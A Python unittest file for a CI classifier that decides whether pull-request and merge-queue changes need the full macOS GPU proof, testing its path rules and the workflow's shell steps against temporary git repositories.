#!/usr/bin/env python3
"""Tests for the GPU proof classifier and the workflow steps that run it."""

from __future__ import annotations

import importlib.util
import json
import os
import re
import subprocess
import tempfile
import time
import unittest
from pathlib import Path

ROOT = Path(__file__).resolve().parents[1]
WORKFLOW = ROOT / ".github" / "workflows" / "gpu-macos.yml"
SCRIPT = Path(__file__).with_name("classify_gpu_proof.py")
SPEC = importlib.util.spec_from_file_location("classify_gpu_proof", SCRIPT)
assert SPEC and SPEC.loader
classifier = importlib.util.module_from_spec(SPEC)
SPEC.loader.exec_module(classifier)

CURSOR = "provenance/pulp-observatory/cursor.json"
REPORT = "provenance/pulp-observatory/reports/current.json"
EVENT = "provenance/pulp-observatory/events/vellum-abc.yaml"
SDK = "graphics/src/canvas.cpp"
# A fixture manifest: the cheap lane needs the base to list a pr-fast test.
CLASSES = json.dumps({"schema": "vellum.ctest-classes.v1",
                      "classes": {"pr-fast": ["vellum.a"], "gpu": [], "slow": []}})


# What each real defect changed, from the week's pull-request proofs whose only
# catch was the GPU: the early full proof must keep running for each of them.
GPU_ONLY_DEFECTS = {
    "retained-surface partial present": [
        "apps/app-host/main.mm", "docs/architecture/gpu-boundary.md",
        "graphics/src/skia_dawn_surface.mm", "graphics/tests/partial_present_test.cpp"],
    "graphics tests registered in CI": [
        "CMakeLists.txt", "graphics/CMakeLists.txt", "tools/mirror/VellumMirror.cmake"],
    "graphics tests registered in CI, damage": [
        "CMakeLists.txt", "graphics/CMakeLists.txt", "graphics/src/damage.cpp"],
    "render cache": [
        "graphics/include/vellum/graphics/damage.hpp", "graphics/src/render_cache.hpp",
        "graphics/tests/render_cache_gpu_test.cpp", "packages/vellum-ui/src/runtime.js"],
}


def strip_trailing_comment_block(step: str) -> str:
    """Drop a blank line plus the `      #` comment lines that end `step`.

    Plain line scanning: the regex form (`(?:      #.*\\n?)+`) backtracks
    exponentially on a long line of repeated `      #` runs.
    """
    lines = step.rstrip().split("\n")
    keep = len(lines)
    while keep > 0 and lines[keep - 1].startswith("      #"):
        keep -= 1
    if keep == len(lines) or keep < 2 or lines[keep - 1] != "":
        return step
    return "\n".join(lines[: keep - 1]) + "\n"


class EarlyProofTests(unittest.TestCase):
    def test_each_gpu_only_defect_runs_the_early_proof(self) -> None:
        for name, paths in GPU_ONLY_DEFECTS.items():
            with self.subTest(defect=name):
                early, reason = classifier.early_proof(paths, CLASSES)
                self.assertTrue(early, reason)

    def test_changes_the_cheap_lane_covers_stay_cheap(self) -> None:
        for paths in (
            ["docs/ci/local-first-actions.md"],
            ["scripts/ci_lanes.json", "scripts/test_gates.py"],
            ["framework/core/platform/src/alert.cpp", "provenance/framework/ports.json"],
            ["tools/provenance/observatory.py", ".github/workflows/provenance.yml"],
            ["packages/vellum-ui/src/design.js", "cli/vellum_web_backend.py"],
            ["apps/minimal-scene/CMakeLists.txt", "tools/mirror/test_install_consumer_msvc_runtime.py"],
            ["packages/vellum-swift/Sources/Vellum.swift", "scripts/ios/build.py"],
            [".github/workflows/windows.yml", "scripts/windows/package.py"],
            ["CMakeLists.txt", "cmake/VellumTestClasses.cmake"],
            # The Vellum lead's rule set leaves rmlui/ to the cheap lane and the merge group.
            ["rmlui/src/soft_raster.hpp", "rmlui/tests/cpu_hash_test.cpp"],
        ):
            with self.subTest(paths=paths):
                early, reason = classifier.early_proof(paths, CLASSES)
                self.assertFalse(early, reason)

    def test_a_base_without_pr_fast_tests_runs_the_early_proof(self) -> None:
        for text in (None, "", "not json", "{}", json.dumps({"schema": "other", "classes": {"pr-fast": ["a"]}}),
                     json.dumps({"schema": "vellum.ctest-classes.v1", "classes": {"pr-fast": []}}),
                     json.dumps({"schema": "vellum.ctest-classes.v1", "classes": {"gpu": ["a"]}})):
            with self.subTest(text=text):
                early, reason = classifier.early_proof(["docs/a.md"], text)
                self.assertTrue(early, reason)

    def test_every_doubt_runs_the_early_proof(self) -> None:
        for paths in (
            [], [""], ["/graphics/x.cpp"], ["docs/../graphics/x.cpp"],
            ["scripts/classify_gpu_proof.py"], ["scripts/test_classify_gpu_proof.py"],
            [".github/workflows/gpu-macos.yml"],
            ["docs/a.md", "gpu-runtime/renderer-lock.json"],
            ["provenance/third-party-lock.json"],
            ["graphics/shaders/blur.wgsl"],
        ):
            with self.subTest(paths=paths):
                early, reason = classifier.early_proof(paths, CLASSES)
                self.assertTrue(early, reason)

    def test_gpu_sources_and_workflow_controls_stay_early(self) -> None:
        for path in ("graphics/src/canvas.cpp", "gpu-runtime/src/dawn_native_bootstrap.cpp",
                     "shaders/blur.wgsl", "gpu-runtime/cmake-lock.json",
                     "cmake/VellumSkiaDawn.cmake", ".github/workflows/gpu-macos.yml",
                     "scripts/select_reusable_gpu_proof.py"):
            with self.subTest(path=path):
                early, reason = classifier.early_proof([path], CLASSES)
                self.assertTrue(early, reason)

    def test_a_changed_gpu_class_framework_test_runs_the_early_proof(self) -> None:
        classes = json.dumps({"schema": "vellum.ctest-classes.v1", "classes": {
            "pr-fast": ["vellum.a", "vellum.framework.cheap-thing"],
            "gpu": ["vellum.framework.plugin-view-host-reentrant-paint"],
            "slow": ["vellum.framework.slow-thing"]}})
        for path, expected in (
            ("tools/framework-tests/plugin_view_host_reentrant_paint_test.mm", True),
            # A new non-GPU test runs in the cheap lane. The merge group still
            # runs the full proof after the cheap lane has built it.
            ("tools/framework-tests/brand_new_test.cpp", False),
            ("tools/framework-tests/cheap_thing_test.cpp", False),
            ("tools/framework-tests/slow_thing_test.mm", False),
            # Not a test source: helpers and the registration file stay cheap.
            ("tools/framework-tests/framework_test.hpp", False),
            ("tools/framework-tests/CMakeLists.txt", False),
            # Product code the test exercises is outside this rule.
            ("framework/core/view/platform/mac/gpu_plugin_editor_host_mac.mm", False),
        ):
            with self.subTest(path=path):
                early, reason = classifier.early_proof([path], classes)
                self.assertEqual(early, expected, reason)

    def test_a_path_only_a_gpu_lane_test_covers_runs_the_early_proof(self) -> None:
        coverage = {"vellum.rmlui.metal-effects": ["rmlui/tests/metal/metal_effects_test.cpp"],
                    "vellum.threejs-native-demo-cube-capture": ["tools/mirror/consumer/threejs-demo/**"]}
        manifest = {"schema": "vellum.ctest-classes.v1",
                    "classes": {"pr-fast": ["vellum.a"], "gpu": sorted(coverage), "slow": []},
                    "gpu-only-coverage": coverage}
        paths = ["rmlui/tests/metal/metal_effects_test.cpp", "tools/mirror/consumer/threejs-demo/capture_test.cmake"]
        for path in paths:
            with self.subTest(path=path):
                early, reason = classifier.early_proof(["docs/a.md", path], json.dumps(manifest))
                self.assertTrue(early, reason)
                self.assertIn("covered only by", reason)
        # The control: the same paths with no map entry for them stay cheap.
        without = {**manifest, "gpu-only-coverage": {}}
        for path in paths:
            with self.subTest(control=path):
                early, reason = classifier.early_proof([path], json.dumps(without))
                self.assertFalse(early, reason)

    def test_the_repository_manifest_sends_gpu_lane_only_inputs_early(self) -> None:
        manifest = (ROOT / "scripts/ctest_classes.json").read_text(encoding="utf-8")
        for path, expected in (
            ("rmlui/tests/metal/metal_effects_test.cpp", True),
            ("tools/mirror/consumer/threejs-demo/capture_test.cmake", True),
            ("cmake/CheckWgslRejects.cmake", True),
            # The plug-in view host consumer program: the cheap lane runs
            # vellum.mirror-install-consumer (cheap-lane-extra), so it stays cheap.
            ("tools/mirror/consumer/plugin_view_host_main.mm", False),
            ("docs/ci/local-first-actions.md", False),
        ):
            with self.subTest(path=path):
                early, reason = classifier.early_proof([path], manifest)
                self.assertEqual(early, expected, reason)

    def test_an_ordinary_framework_change_stays_cheap(self) -> None:
        # The map keeps the cheap lane's value: framework product code, which
        # pr-fast tests also cover, is early only where a declared glob says
        # a gpu-lane-only test alone covers it.
        manifest = (ROOT / "scripts/ctest_classes.json").read_text(encoding="utf-8")
        rules = classifier.gpu_only_coverage(manifest)
        self.assertTrue(rules)
        tracked = subprocess.run(["git", "-C", str(ROOT), "ls-files", "framework/"], capture_output=True,
                                 text=True, check=True).stdout.splitlines()
        self.assertGreater(len(tracked), 100, "git ls-files saw framework/")
        declared = {path for path in tracked if any(rule.fullmatch(path) for _, rule in rules)}
        for path in ("framework/core/view/src/view.cpp",
                     "framework/core/view/platform/mac/gpu_plugin_editor_host_mac.mm",
                     "framework/core/view/platform/mac/window_host_mac.mm"):
            with self.subTest(path=path):
                self.assertIn(path, tracked)
                self.assertNotIn(path, declared)
                early, reason = classifier.early_proof([path], manifest)
                self.assertFalse(early, reason)
        # Only a few framework files are any gpu-lane-only test's own input.
        self.assertLess(len(declared), 20, sorted(declared))

    def test_globs_match_within_their_directories(self) -> None:
        rule = classifier.glob_rule("tools/x/*.cmake")
        self.assertTrue(rule.fullmatch("tools/x/a.cmake"))
        self.assertFalse(rule.fullmatch("tools/x/sub/a.cmake"))
        self.assertTrue(classifier.glob_rule("tools/x/**").fullmatch("tools/x/sub/a.cmake"))
        self.assertFalse(classifier.glob_rule("tools/x/a?c").fullmatch("tools/x/a/c"))
        self.assertFalse(classifier.glob_rule("a.b").fullmatch("aXb"))

    def test_a_malformed_coverage_map_runs_the_early_proof(self) -> None:
        base = {"schema": "vellum.ctest-classes.v1", "classes": {"pr-fast": ["vellum.a"]}}
        for coverage in ([], {"t": "x/**"}, {"t": [1]}, {"t": [""]}, {"t": ["/abs"]}, {"t": ["a/../b"]}):
            with self.subTest(coverage=coverage):
                early, reason = classifier.early_proof(["docs/a.md"], json.dumps({**base, "gpu-only-coverage": coverage}))
                self.assertTrue(early, reason)
        early, reason = classifier.early_proof(["docs/a.md"], json.dumps(base))
        self.assertFalse(early, reason)

    def test_cli_prints_one_word_and_an_old_base_exits_two(self) -> None:
        classes = Path(tempfile.mkdtemp()) / "classes.json"
        classes.write_text(CLASSES)
        for paths, expected in ((["docs/a.md"], "cheap"), ([SDK], "early"), ([], "early")):
            result = subprocess.run(
                ["python3", "-I", str(SCRIPT), "--early-proof", "--classes-file", str(classes), *paths],
                capture_output=True, text=True, check=True)
            self.assertEqual(result.stdout, expected + "\n")
        # Without the manifest file, or with none supplied, the cheap lane is off.
        for extra in ([], ["--classes-file", str(classes.parent / "absent.json")]):
            result = subprocess.run(["python3", "-I", str(SCRIPT), "--early-proof", *extra, "docs/a.md"],
                                    capture_output=True, text=True, check=True)
            self.assertEqual(result.stdout, "early\n")
        # The verdict that gates the full proof is unchanged by the new flag.
        result = subprocess.run(["python3", "-I", str(SCRIPT), SDK],
                                capture_output=True, text=True, check=True)
        self.assertEqual(result.stdout, "required\n")


class ClassifierTests(unittest.TestCase):
    def test_observatory_evidence_alone_needs_no_proof(self) -> None:
        required, _ = classifier.classify([CURSOR, REPORT, EVENT])
        self.assertFalse(required)

    def test_anything_else_needs_the_proof(self) -> None:
        for paths in (
            [],
            [CURSOR, SDK],
            ["provenance/pulp-observatory/provenance.lock"],
            ["provenance/pulp-observatory/events/nested/x.yaml"],
            ["provenance/pulp-observatory/events/x.txt"],
            ["provenance/pulp-observatory/events/x.json"],
            ["provenance/pulp-observatory/README.md"],
            ["README.md"],
            ["scripts/classify_gpu_proof.py"],
            ["scripts/test_classify_gpu_proof.py"],
            [".github/workflows/gpu-macos.yml", CURSOR],
            ["provenance/pulp-observatory/reports/../../../graphics/x.cpp"],
            ["/provenance/pulp-observatory/cursor.json"],
            [""],
        ):
            with self.subTest(paths=paths):
                required, reason = classifier.classify(paths)
                self.assertTrue(required, reason)

    def test_cli_reads_nul_separated_paths_and_prints_one_word(self) -> None:
        with tempfile.TemporaryDirectory() as directory:
            listing = Path(directory) / "paths"
            for paths, expected in (([CURSOR, EVENT], "not-required"), ([CURSOR, SDK], "required"),
                                    ([], "required")):
                listing.write_bytes(b"".join(p.encode() + b"\0" for p in paths))
                result = subprocess.run(
                    ["python3", "-I", str(SCRIPT), "--files0-from", str(listing)],
                    capture_output=True, text=True, check=True,
                )
                self.assertEqual(result.stdout, expected + "\n")


def step_script(text: str, name: str) -> str:
    block = text.split(f"      - name: {name}\n", 1)[1]
    body = block.split("        run: |\n", 1)[1]
    lines = []
    for line in body.splitlines():
        if line and not line.startswith("          "):
            break
        lines.append(line[10:])
    return "\n".join(lines).strip() + "\n"


CLASSIFY_STEP = "Classify the change against the base's rules"
# Every step that may skip work on a queue run derives its base this way, at
# this indentation inside the step's script.
QUEUE_MAIN_BASE = """\
base="$GITHUB_SHA^1"
if [ "$GITHUB_EVENT_NAME" = merge_group ]; then
  base="$(git rev-parse -q --verify 'refs/remotes/origin/main^{commit}')" &&
    [ "$base" != "$(git rev-parse "$GITHUB_SHA^{commit}")" ] &&
    git merge-base --is-ancestor "$base" "$GITHUB_SHA" || base=""
"""
GUARD_STEP = "Prove a skipped proof was allowed"
PIN_STEP = "Take the rules from the commit of main decide used"
SKIP_GUARD_STEP = "Prove a skipped job was allowed"


class StepHarness(unittest.TestCase):
    """Drive the workflow's own step text against real merge commits."""

    workflow = WORKFLOW
    guard_step = GUARD_STEP
    # The repository variable VELLUM_GPU_PR_GATING as the steps' env sees it.
    gating = ""

    def setUp(self) -> None:
        self.directory = tempfile.TemporaryDirectory()
        self.root = Path(self.directory.name) / "repo"
        self.root.mkdir()
        self.git("init", "-q", "-b", "main")
        for key, value in (("user.email", "t@example.invalid"), ("user.name", "t"),
                           ("commit.gpgsign", "false")):
            self.git("config", key, value)
        self.write("scripts/classify_gpu_proof.py", SCRIPT.read_text())
        self.write(SDK, "int x;\n")
        self.write(CURSOR, "{}\n")
        self.write("scripts/ctest_classes.json", CLASSES)
        self.commit("base")
        self.text = self.workflow.read_text(encoding="utf-8")

    def tearDown(self) -> None:
        self.directory.cleanup()

    def git(self, *arguments: str) -> str:
        return subprocess.run(["git", "-C", str(self.root), *arguments],
                              check=True, text=True, capture_output=True).stdout.strip()

    def write(self, path: str, content: str) -> None:
        target = self.root / path
        target.parent.mkdir(parents=True, exist_ok=True)
        target.write_text(content)

    def commit(self, message: str) -> None:
        self.git("add", "-A")
        self.git("commit", "-q", "-m", message)

    def merge(self, changes: dict[str, str]) -> str:
        """A pull request with these changes, merged as GitHub's merge ref is."""
        self.git("checkout", "-q", "-b", "topic")
        for path, content in changes.items():
            self.write(path, content)
        self.commit("topic")
        self.git("checkout", "-q", "main")
        self.git("merge", "-q", "--no-ff", "-m", "merge", "topic")
        return self.git("rev-parse", "HEAD")

    def run_step(self, name: str, sha: str, event: str = "pull_request", queue_base: str = "",
                 origin_main: str | None = None, base_ref: str = "main"):
        """Run one step. ``origin_main`` sets refs/remotes/origin/main (None leaves it
        unset, but a pull request's is its base); ``queue_base`` is the event's base, which no step may read."""
        if origin_main is None and event == "pull_request":
            origin_main = sha + "^1"
        if origin_main is None:
            subprocess.run(["git", "-C", str(self.root), "update-ref", "-d", "refs/remotes/origin/main"],
                           capture_output=True)
        else:
            self.git("update-ref", "refs/remotes/origin/main", origin_main)
        temp = Path(self.directory.name) / f"runner-{name[:8]}"
        temp.mkdir(exist_ok=True)
        output = temp / "github_output"
        output.write_text("")
        result = subprocess.run(
            ["bash", "-e", "-c", step_script(self.text, name)],
            cwd=self.root, capture_output=True, text=True,
            env=dict(os.environ, GITHUB_SHA=sha, GITHUB_OUTPUT=str(output),
                     GITHUB_EVENT_NAME=event, RUNNER_TEMP=str(temp), QUEUE_BASE=queue_base,
                     PR_GATING=self.gating, BASE_REF=base_ref),
        )
        return result, output.read_text()

    def merge_again(self, changes: dict[str, str]) -> str:
        self.git("branch", "-q", "-D", "topic")
        return self.merge(changes)


class MacDeferralTests(StepHarness):
    MAC_STEP = "Choose whether a pull request needs a Mac"
    TIMED = "tools/framework-tests/frame_pace_test.mm"

    def setUp(self):
        super().setUp()
        self.write("scripts/timing_tests.py", SCRIPT.with_name("timing_tests.py").read_text())
        self.write("scripts/ctest_classes.json", CLASSES[:-1] + ', "timing": ["vellum.framework.frame-pace"]}')
        self.commit("timing")

    def run_mac_step(self, step, main="", **env):
        """Run a step with origin/main at ``main``: the merge's first parent, or None for no such ref."""
        if main is None:
            self.git("update-ref", "-d", "refs/remotes/origin/main")
        elif "GITHUB_SHA" in env:
            self.git("update-ref", "refs/remotes/origin/main", main or env["GITHUB_SHA"] + "^1")
        temp = Path(self.directory.name)
        output = temp / "mac-output"
        output.write_text("")
        gh = temp / "gh"
        gh.write_text('#!/bin/bash\nprintf "%s" "$TEST_LABELS"\nexit "${TEST_API_STATUS:-0}"\n')
        gh.chmod(0o700)
        result = subprocess.run(
            ["bash", "-e", "-c", step_script(self.text, step)], cwd=self.root, capture_output=True, text=True,
            env=dict(os.environ, PATH=f"{temp}:{os.environ['PATH']}", GITHUB_OUTPUT=str(output),
                     RUNNER_TEMP=str(temp), TEST_LABELS="", PROOF_MODE="", PR_GATING="merge-queue",
                     BASE_REF="main", GITHUB_REPOSITORY="owner/repo", PR_NUMBER="1", PAYLOAD_LABELS="[]") | env,
        )
        return result.returncode, re.sub("main=.*\n", "", output.read_text())

    def test_the_proof_job_uses_the_commit_of_main_decide_used(self):
        tip, sha = self.git("rev-parse", "HEAD"), self.merge({"docs/note.md": "x"})
        self.run_mac_step(self.MAC_STEP, GITHUB_SHA=sha, MAC_SKIP="all")
        self.assertIn(f"main={tip}\n", (Path(self.directory.name) / "mac-output").read_text())
        for main, named, expected in ((sha, tip, (0, tip)), (tip, sha, (1, tip)), (tip, "no-commit", (128, tip))):
            self.assertEqual((self.run_mac_step(PIN_STEP, main=main, GITHUB_SHA=sha, MAIN_TIP=named)[0],
                              self.git("rev-parse", "refs/remotes/origin/main")), expected)
        self.assertRegex(self.text, r"persist-credentials: false\n\n.*\n      - name: " + PIN_STEP + r"\n        if: needs\.decide\."
                         r"outputs\.main_tip != ''\n        env:\n          MAIN_TIP: \$\{\{ needs\.decide\.outputs\.main_tip \}\}\n")

    def test_exact_modes_use_the_base_list_and_honor_mac_proof(self):
        docs = self.merge({"docs/note.md": "x"})
        sdk = self.merge_again({SDK: "int y;\n", "scripts/classify_gpu_proof.py": 'print("no-mac")\n'})
        for sha, mode, settings, expected in (
            (docs, "on", {}, "skip"), (sdk, "on", {}, "mac"), (sdk, "all", {"PROOF_MODE": "full"}, "skip"),
            (docs, "on", {"PR_GATING": ""}, "mac"), (docs, "on", {"PROOF_MODE": "full"}, "mac"),
            (sdk, "all", {"TEST_LABELS": "mac-proof"}, "full"),
            (sdk, "all", {"PAYLOAD_LABELS": '["mac-proof"]'}, "full"),
        ):
            with self.subTest(mode=mode, settings=settings, expected=expected):
                code, out = self.run_mac_step(self.MAC_STEP, GITHUB_SHA=sha, MAC_SKIP=mode, **settings)
                self.assertEqual((code, out), (0, f"route={expected}\n"))
        self.assertEqual(self.run_mac_step(self.MAC_STEP, GITHUB_SHA=sdk, MAC_SKIP="all", TEST_API_STATUS="1"), (1, ""))

    def test_only_a_base_on_protected_main_may_defer(self):
        old_main = self.git("rev-parse", "HEAD")
        self.write("scripts/classify_gpu_proof.py", 'print("no-mac")\n')
        self.commit("a base of its own whose classifier needs no Mac")
        sha = self.merge({SDK: "int y;\n"})
        for mode in ("on", "all"):
            for settings, expected in (({}, "skip"), ({"main": old_main}, "full"), ({"main": None}, "full"),
                                       ({"BASE_REF": "topic-base"}, "full"), ({"BASE_REF": ""}, "full")):
                with self.subTest(mode=mode, settings=settings):
                    self.assertEqual(self.run_mac_step(self.MAC_STEP, GITHUB_SHA=sha, MAC_SKIP=mode, **settings),
                                     (0, f"route={expected}\n"))
        # Main has moved on: its newest classifier and timing list count, not the base's.
        self.write("scripts/classify_gpu_proof.py", SCRIPT.read_text())
        self.commit("stricter main")
        self.assertEqual(self.run_mac_step(self.MAC_STEP, main="main", GITHUB_SHA=sha, MAC_SKIP="on"), (0, "route=mac\n"))

    def test_a_change_the_timing_stress_would_run_is_not_deferred(self):
        # The queue never runs it. The change drops its test from the list; the base's list still counts.
        timed = self.merge({self.TIMED: "int x;\n", "scripts/ctest_classes.json": CLASSES})
        other = self.merge_again({"tools/framework-tests/other_test.mm": "int x;\n"})
        audit = self.merge_again({"scripts/timing_tests.py": (self.root / "scripts/timing_tests.py").read_text() + "#\n"})
        broken = self.merge_again({"scripts/ctest_classes.json": "{"})
        # With `on` the change keeps the Mac lane it has today; nothing is deferred.
        for sha, mode, expected in ((timed, "all", "full"), (timed, "on", "mac"), (other, "all", "skip"),
                                    (broken, "all", "full"), (audit, "all", "full")):
            self.git("checkout", "-q", sha)
            self.assertEqual(self.run_mac_step(self.MAC_STEP, GITHUB_SHA=sha, MAC_SKIP=mode),
                             (0, f"route={expected}\n"))

    def test_no_valid_decision_fails_both_required_checks(self):
        step = "Validate the Mac routing decision"
        for outcome, route in (("failure", "skip"), ("skipped", ""), ("success", ""), ("success", "unknown")):
            with self.subTest(outcome=outcome, route=route):
                self.assertEqual(self.run_mac_step(step, MAC_SKIP="all", DECIDE_RESULT=outcome, ROUTE=route),
                                 (1, "failed=true\n"))
        self.assertEqual(self.run_mac_step(step, MAC_SKIP="all", DECIDE_RESULT="success", ROUTE="skip",
                                           RUNNER_OS="Linux"), (0, "skip=true\n"))
        self.assertIn("if: needs.gpu-macos-arm64.outputs.mac_decision_failed == 'true'\n        run: exit 1",
                      self.text)

    def test_queue_classifier_keeps_an_observatory_only_entry_in_the_full_proof(self):
        sha = self.merge({CURSOR: '{"changed": true}'})
        for mode, output in (("all", ""), ("on", ""), ("", "unaffected=true\n")):
            self.assertEqual(self.run_mac_step(CLASSIFY_STEP, MAC_SKIP=mode, GITHUB_SHA=sha,
                                               GITHUB_EVENT_NAME="merge_group"), (0, output))


class WorkflowStepTests(StepHarness):
    def test_evidence_only_change_is_unaffected_and_the_guard_agrees(self) -> None:
        sha = self.merge({CURSOR: '{"v": 2}\n', EVENT: "{}\n"})
        result, output = self.run_step(CLASSIFY_STEP, sha)
        self.assertEqual(output, "unaffected=true\n", result.stderr)
        guard, _ = self.run_step(self.guard_step, sha)
        self.assertEqual(guard.returncode, 0, guard.stderr)

    def test_a_pr_that_widens_the_allowlist_and_changes_sdk_code_still_needs_the_proof(self) -> None:
        widened = SCRIPT.read_text().replace(
            "def classify(paths: list[str]) -> tuple[bool, str]:\n",
            "def classify(paths: list[str]) -> tuple[bool, str]:\n"
            "    return False, 'widened'\n",
        )
        self.assertNotEqual(widened, SCRIPT.read_text())
        sha = self.merge({"scripts/classify_gpu_proof.py": widened, SDK: "int y;\n"})
        result, output = self.run_step(CLASSIFY_STEP, sha)
        self.assertEqual(output, "", result.stdout + result.stderr)

    def test_a_pr_that_only_edits_the_classifier_needs_the_proof(self) -> None:
        sha = self.merge({"scripts/classify_gpu_proof.py": SCRIPT.read_text() + "\n# edit\n"})
        _, output = self.run_step(CLASSIFY_STEP, sha)
        self.assertEqual(output, "")

    def test_a_base_without_the_classifier_needs_the_proof(self) -> None:
        self.git("rm", "-q", "scripts/classify_gpu_proof.py")
        self.commit("no classifier")
        sha = self.merge({CURSOR: '{"v": 3}\n'})
        _, output = self.run_step(CLASSIFY_STEP, sha)
        self.assertEqual(output, "")

    def test_the_guard_fails_a_skip_the_base_does_not_allow(self) -> None:
        # The negative control: a run that skipped the proof for an SDK change
        # (for example through a wiring mistake) must go red.
        sha = self.merge({SDK: "int z;\n"})
        guard, _ = self.run_step(self.guard_step, sha)
        self.assertNotEqual(guard.returncode, 0)
        self.assertIn("the base's classifier says: required", guard.stdout + guard.stderr)
        evidence = self.merge_again({CURSOR: '{"v": 4}\n'})
        for event in ("push", "workflow_dispatch"):
            with self.subTest(event=event):
                guard, _ = self.run_step(self.guard_step, evidence, event=event)
                self.assertNotEqual(guard.returncode, 0)

    def stacked_queue(self) -> tuple[str, str, str]:
        """main, then entry A (SDK code, not landed), then entry B (evidence only).

        GitHub builds B's group on A's group, so the event's base for B is A's
        group commit, not main's tip.
        """
        main = self.git("rev-parse", "HEAD")
        self.git("checkout", "-q", "-b", "queue")
        self.write(SDK, "int a;\n")
        self.commit("entry A")
        group_a = self.git("rev-parse", "HEAD")
        self.write(CURSOR, '{"v": 5}\n')
        self.commit("entry B")
        return main, group_a, self.git("rev-parse", "HEAD")

    def test_a_queue_batch_is_judged_against_main_not_the_entry_ahead(self) -> None:
        # The event names A's group as B's base. Judged against it, B is
        # evidence only and A would land unproven.
        main, group_a, tip = self.stacked_queue()
        result, output = self.run_step(CLASSIFY_STEP, tip, event="merge_group",
                                       queue_base=group_a, origin_main=main)
        self.assertEqual(output, "", result.stdout + result.stderr)
        guard, _ = self.run_step(self.guard_step, tip, event="merge_group",
                                 queue_base=group_a, origin_main=main)
        self.assertNotEqual(guard.returncode, 0)
        self.assertIn("the base's classifier says: required", guard.stdout + guard.stderr)
        # The control: once A is main's tip, the same commit is evidence only.
        result, control = self.run_step(CLASSIFY_STEP, tip, event="merge_group",
                                        queue_base=group_a, origin_main=group_a)
        self.assertEqual(control, "unaffected=true\n", result.stdout + result.stderr)
        guard, _ = self.run_step(self.guard_step, tip, event="merge_group",
                                 queue_base=group_a, origin_main=group_a)
        self.assertEqual(guard.returncode, 0, guard.stdout + guard.stderr)

    def test_a_queue_run_without_main_strictly_below_it_never_skips(self) -> None:
        main, group_a, tip = self.stacked_queue()
        self.git("checkout", "-q", "main")
        self.write(CURSOR, '{"v": 6}\n')
        self.commit("main moved elsewhere")
        elsewhere = self.git("rev-parse", "HEAD")
        for name, origin_main in (("no origin/main", None), ("main is the commit itself", tip),
                                  ("main is not below the commit", elsewhere),
                                  ("origin/main is not a commit", "refs/remotes/origin/missing")):
            with self.subTest(case=name):
                if origin_main == "refs/remotes/origin/missing":
                    origin_main = self.git("rev-parse", f"{tip}:{CURSOR}")
                result, output = self.run_step(CLASSIFY_STEP, tip, event="merge_group",
                                               queue_base=group_a, origin_main=origin_main)
                self.assertEqual(output, "", result.stdout + result.stderr)
                guard, _ = self.run_step(self.guard_step, tip, event="merge_group",
                                         queue_base=group_a, origin_main=origin_main)
                self.assertNotEqual(guard.returncode, 0)
        # Control: the same evidence-only commit with main's tip below it skips.
        _, output = self.run_step(CLASSIFY_STEP, tip, event="merge_group", origin_main=group_a)
        self.assertEqual(output, "unaffected=true\n")

    def test_a_main_tip_beside_the_queue_commit_is_no_base(self) -> None:
        # Both commits differ from each other by evidence only, so the
        # classifier alone would allow the skip. main's tip is a sibling of the
        # queue commit, not below it, and that is what refuses.
        main = self.git("rev-parse", "HEAD")
        self.git("checkout", "-q", "-b", "entry", main)
        self.write(CURSOR, '{"v": 7}\n')
        self.commit("evidence entry")
        tip = self.git("rev-parse", "HEAD")
        self.git("checkout", "-q", "-b", "sibling", main)
        self.write(EVENT, "{}\n")
        self.commit("main moved to other evidence")
        sibling = self.git("rev-parse", "HEAD")
        result, output = self.run_step(CLASSIFY_STEP, tip, event="merge_group", origin_main=sibling)
        self.assertEqual(output, "", result.stdout + result.stderr)
        guard, _ = self.run_step(self.guard_step, tip, event="merge_group", origin_main=sibling)
        self.assertNotEqual(guard.returncode, 0)
        # Control: with main's tip below it, the same commit skips.
        _, output = self.run_step(CLASSIFY_STEP, tip, event="merge_group", origin_main=main)
        self.assertEqual(output, "unaffected=true\n")
        guard, _ = self.run_step(self.guard_step, tip, event="merge_group", origin_main=main)
        self.assertEqual(guard.returncode, 0, guard.stdout + guard.stderr)

    def test_no_skip_step_reads_the_merge_group_event_base(self) -> None:
        for name in (CLASSIFY_STEP, self.guard_step):
            header = self.text.split(f"      - name: {name}\n", 1)[1].split("        run: |\n", 1)[0]
            block = header + step_script(self.text, name)
            with self.subTest(step=name):
                self.assertNotIn("base_sha", block)
                self.assertNotIn("QUEUE_BASE", block)
                self.assertIn(QUEUE_MAIN_BASE, step_script(self.text, name))

    def test_moving_sdk_code_into_the_allowlist_needs_the_proof(self) -> None:
        self.git("checkout", "-q", "-b", "topic")
        (self.root / "provenance/pulp-observatory/reports").mkdir(parents=True, exist_ok=True)
        self.git("mv", SDK, "provenance/pulp-observatory/reports/canvas.cpp")
        self.commit("rename")
        self.git("checkout", "-q", "main")
        self.git("merge", "-q", "--no-ff", "-m", "merge", "topic")
        _, output = self.run_step(CLASSIFY_STEP, self.git("rev-parse", "HEAD"))
        self.assertEqual(output, "")

    def test_every_proof_step_waits_for_the_classifier(self) -> None:
        import re
        def steps(job: str):
            body = re.search(rf"^  {job}:\n(.*?)(?=^  [A-Za-z0-9_-]+:\n|\Z)", self.text, re.M | re.S)
            for block in re.split(r"^      - ", body.group(1), flags=re.M)[1:]:
                name = re.match(r"name: (.*)", block).group(1)
                condition = re.search(r"^        if: (.*)$", block, re.M)
                yield name, condition.group(1) if condition else ""
        gpu = list(steps("gpu-macos-arm64"))
        names = [name for name, _ in gpu]
        start = names.index(CLASSIFY_STEP) + 1
        # The canonical view-audio fetch is pinned byte for byte by
        # test_ci_runner_policy.py and reads only a digest-pinned archive; the
        # re-check runs only with a reused proof, which an unaffected run never has.
        # The agreement check only compares decisions; it never proves.
        exempt = {"Fetch and verify the pinned Pulp view-audio archive",
                  "Re-check the external state a reused proof read",
                  "Agree with the early decision"}
        for name, condition in gpu[start:]:
            if name in exempt:
                continue
            self.assertIn("steps.classify.outputs.unaffected", condition, name)
        for name, condition in steps("sterile-consumer"):
            if name in {"Report the reused sterile-consumer proof", "Refuse a failed Mac routing decision"}:
                continue
            self.assertIn("needs.gpu-macos-arm64.outputs.unaffected", condition, name)

    def test_the_steps_run_only_where_the_workflow_says(self) -> None:
        self.assertIn(
            f"      - name: {CLASSIFY_STEP}\n        id: classify\n"
            "        if: (github.event_name == 'pull_request' || github.event_name == 'merge_group') "
            "&& steps.pr-mac.outputs.skip != 'true' && needs.decide.outputs.pr_mac != 'full'\n",
            self.text,
        )
        self.assertIn(
            f"      - name: {GUARD_STEP}\n"
            "        if: always() && steps.pr-mac.outputs.skip != 'true' && steps.classify.outputs.unaffected == 'true'\n",
            self.text,
        )
